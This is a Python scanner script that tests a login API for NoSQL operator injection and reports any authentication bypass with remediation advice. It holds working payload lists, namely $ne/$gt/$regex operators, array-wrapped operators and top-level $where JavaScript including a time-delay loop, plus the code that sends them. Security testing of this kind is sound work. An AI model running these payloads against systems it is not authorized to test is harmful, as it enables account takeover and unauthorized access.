#!/usr/bin/env python3
"""nosqli.py — NoSQL Operator Injection Detector.

Vectors:
  1. Value-based operator injection ($ne, $gt, $regex, $in, $exists) in place of a string
  2. Field-name injection ($where as a top-level key — JS execution context)
  3. Array-wrapping injection (password: [{"$ne": null}]) for frameworks that
     auto-unwrap single-element arrays before validation
  4. $where JavaScript injection for blind boolean / time-based confirmation
  5. Differential confirmation against a known-bad string-password baseline

    python TOOLS/nosqli.py --url http://127.0.0.1:9200/api/login --user-field username
"""
import argparse
import difflib
import json
import os
import sys
import time
import urllib.error
import urllib.request

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from vibe_core import VibeTool
from privacy_guard import privacy_user_agent

# ---------------------------------------------------------------------------
# Value-based operator payloads (used in place of the password string)
# ---------------------------------------------------------------------------
OPERATORS = [
    ("$ne null",        {"$ne": None}),
    ("$ne empty",        {"$ne": ""}),
    ("$ne bogus",        {"$ne": "definitely_wrong_pw_zzz"}),
    ("$gt empty",        {"$gt": ""}),
    ("$gte empty",       {"$gte": ""}),
    ("$regex any",       {"$regex": ".*"}),
    ("$regex anchor",    {"$regex": "^"}),
    ("$exists true",     {"$exists": True}),
    ("$in wordlist",     {"$in": ["", "a", "admin", "password", "123456"]}),
    ("$nin empty",       {"$nin": [""]}),
    ("$not-$eq-wrong",   {"$not": {"$eq": "wrong"}}),
]

# Array-wrapping variant — some ORMs/validators unwrap a single-element array
# before passing to the query, silently coercing back to an operator dict.
ARRAY_WRAPPED_OPERATORS = [
    ("array[$ne null]",  [{"$ne": None}]),
    ("array[$gt empty]", [{"$gt": ""}]),
]

# $where JavaScript injection — top-level field, not a value substitution.
# This targets MongoDB's deprecated-but-still-common $where clause which
# executes arbitrary JS server-side against the current document.
WHERE_PAYLOADS = [
    ("$where always-true",     "function() { return true; }"),
    ("$where always-true-expr","1 == 1"),
    ("$where sleep-1s",        "function() { var d = new Date(); var n = d.getTime() + 1000; while (new Date().getTime() < n) {}; return true; }"),
    ("$where field-compare",   "this.username == this.password"),
]

SUCCESS_HINTS = (
    '"ok": true', '"ok":true', "token", "welcome", "dashboard",
    "success", "logged in", '"authenticated": true', '"authenticated":true',
    "session", "jwt", "bearer",
)

TIME_DELAY_THRESHOLD = 0.7  # seconds — $where sleep payload injects ~1s


class NoSQLi(VibeTool):
    def __init__(self, base):
        super().__init__("NoSQLi", "NoSQL Operator Injection Detector")
        self.base = base
        self.findings = 0

    def _post(self, obj):
        start = time.perf_counter()
        try:
            req = urllib.request.Request(
                self.base, data=json.dumps(obj).encode(), method="POST",
                headers={"User-Agent": privacy_user_agent("NoSQLi"),
                         "Content-Type": "application/json", "Accept": "*/*"})
            with urllib.request.urlopen(req, timeout=12) as r:
                return r.getcode(), r.read(20000).decode("utf-8", "replace"), time.perf_counter() - start
        except urllib.error.HTTPError as e:
            return e.code, e.read(20000).decode("utf-8", "replace"), time.perf_counter() - start
        except Exception as e:
            return 0, str(e), time.perf_counter() - start

    def _is_bypass(self, b_st, b_body, st, body):
        low = body.lower()
        b_low = b_body.lower()
        return (
            (st == 200 and b_st in (401, 403)) or
            (any(h in low for h in SUCCESS_HINTS) and not any(h in b_low for h in SUCCESS_HINTS)) or
            (st < 400 and difflib.SequenceMatcher(None, b_body, body).ratio() < 0.6)
        )

    def _test_value_operators(self, user_field, pass_field, username, b_st, b_body):
        self.log("=== VALUE-BASED OPERATOR INJECTION ===")
        for label, op in OPERATORS:
            st, body, _ = self._post({user_field: username, pass_field: op})
            if self._is_bypass(b_st, b_body, st, body):
                self.log(
                    f"NoSQL INJECTION CONFIRMED — password:{label} bypassed auth "
                    f"({b_st}→{st}).",
                    "hack",
                )
                self.log(f"  response: {body[:140].strip()}", "crit")
                self.record_finding(
                    title=f"NoSQL Operator Injection ({label})",
                    severity="critical",
                    location=self.base,
                    evidence=f"Payload: {{'{pass_field}': {op!r}}} → HTTP {b_st}→{st}. Response: {body[:160]}",
                    recommendation=(
                        "Reject non-string values for authentication fields before building the query. "
                        "Use a schema validator (e.g. Joi, Zod, Mongoose strict schemas) that rejects objects/arrays "
                        "where a string is expected."
                    ),
                    cwe="CWE-943",
                    owasp="A03:2021-Injection",
                )
                self.findings += 1
                return True
            else:
                self.log(f"  {label}: rejected ({st})", "pass")
        return False

    def _test_array_wrapped(self, user_field, pass_field, username, b_st, b_body):
        self.log("=== ARRAY-WRAPPED OPERATOR INJECTION ===")
        for label, op in ARRAY_WRAPPED_OPERATORS:
            st, body, _ = self._post({user_field: username, pass_field: op})
            if self._is_bypass(b_st, b_body, st, body):
                self.log(
                    f"NoSQL INJECTION CONFIRMED via array-wrapping — password:{label} "
                    f"bypassed auth ({b_st}→{st}). Framework unwraps single-element arrays.",
                    "hack",
                )
                self.record_finding(
                    title=f"NoSQL Injection via Array-Wrapped Operator ({label})",
                    severity="critical",
                    location=self.base,
                    evidence=f"Payload: {{'{pass_field}': {op!r}}} → HTTP {b_st}→{st}.",
                    recommendation=(
                        "Validate that request body fields are the expected scalar type (string), "
                        "not arrays or objects, before any ORM/driver processes them."
                    ),
                    cwe="CWE-943",
                    owasp="A03:2021-Injection",
                )
                self.findings += 1
                return True
            else:
                self.log(f"  {label}: rejected ({st})", "pass")
        return False

    def _test_where_injection(self, user_field, pass_field, username, b_st, b_body, b_lat):
        """
        $where is a top-level MongoDB query operator that runs arbitrary JS.
        Some APIs naively merge client JSON into the query filter, letting an
        attacker inject $where as a sibling key (not a value substitution).
        """
        self.log("=== $where JAVASCRIPT INJECTION ===")
        bypass_found = False
        for label, js in WHERE_PAYLOADS:
            payload = {user_field: username, pass_field: "wrong_pw_zzz", "$where": js}
            st, body, lat = self._post(payload)

            if "sleep" in label:
                # Time-based confirmation: compare against baseline latency
                delta = lat - b_lat
                if lat >= b_lat + TIME_DELAY_THRESHOLD:
                    self.log(
                        f"$where TIME-BASED INJECTION CONFIRMED — {label} added +{delta:.2f}s "
                        f"(server executed injected JS server-side)",
                        "hack",
                    )
                    self.record_finding(
                        title="NoSQL $where JavaScript Injection (time-based)",
                        severity="critical",
                        location=self.base,
                        evidence=f"Injecting top-level '$where' with a 1s busy-loop added +{delta:.2f}s to response time.",
                        recommendation=(
                            "Never allow client-supplied keys to become query operators. Whitelist allowed "
                            "body fields explicitly; strip any key starting with '$' before query construction. "
                            "Disable $where entirely (MongoDB: javascriptEnabled=false)."
                        ),
                        cwe="CWE-943",
                        owasp="A03:2021-Injection",
                    )
                    self.findings += 1
                    bypass_found = True
                else:
                    self.log(f"  {label}: no delay (+{delta:.2f}s)", "info")
                continue

            if self._is_bypass(b_st, b_body, st, body):
                self.log(
                    f"$where INJECTION CONFIRMED — {label} bypassed auth ({b_st}→{st})",
                    "hack",
                )
                self.record_finding(
                    title=f"NoSQL $where JavaScript Injection ({label})",
                    severity="critical",
                    location=self.base,
                    evidence=f"Top-level '$where': {js!r} → HTTP {b_st}→{st}. Response: {body[:160]}",
                    recommendation=(
                        "Never allow client-supplied keys to become query operators. Whitelist allowed "
                        "body fields explicitly; strip any key starting with '$' before query construction."
                    ),
                    cwe="CWE-943",
                    owasp="A03:2021-Injection",
                )
                self.findings += 1
                bypass_found = True
            else:
                self.log(f"  {label}: rejected ({st})", "pass")
        return bypass_found

    def run(self, user_field, pass_field, username):
        self.banner()
        self.log(f"NoSQL operator-injection test: {self.base}")
        b_st, b_body, b_lat = self._post({user_field: username, pass_field: "definitely_wrong_pw_zzz"})
        self.log(f"Baseline (bad string pw): status={b_st} lat={b_lat * 1000:.0f}ms")

        found = False
        found |= self._test_value_operators(user_field, pass_field, username, b_st, b_body)
        found |= self._test_array_wrapped(user_field, pass_field, username, b_st, b_body)
        found |= self._test_where_injection(user_field, pass_field, username, b_st, b_body, b_lat)

        self.log("=" * 48)
        if self.findings:
            self.log(f"NoSQL operator injection present — {self.findings} confirmed vector(s).", "hack")
        else:
            self.log("No NoSQL injection — input is coerced/validated across all vectors.", "pass")
        return 0


def main(argv=None):
    p = argparse.ArgumentParser(description="NoSQLi — NoSQL Operator Injection Detector")
    p.add_argument("--url", required=True)
    p.add_argument("--user-field", default="username")
    p.add_argument("--pass-field", default="password")
    p.add_argument("--user", dest="username", default="admin")
    p.add_argument("-v", "--version", action="version", version="NoSQLi 2.0.0")
    args = p.parse_args(argv)
    return NoSQLi(args.url).run(args.user_field, args.pass_field, args.username)


if __name__ == "__main__":
    sys.exit(main())
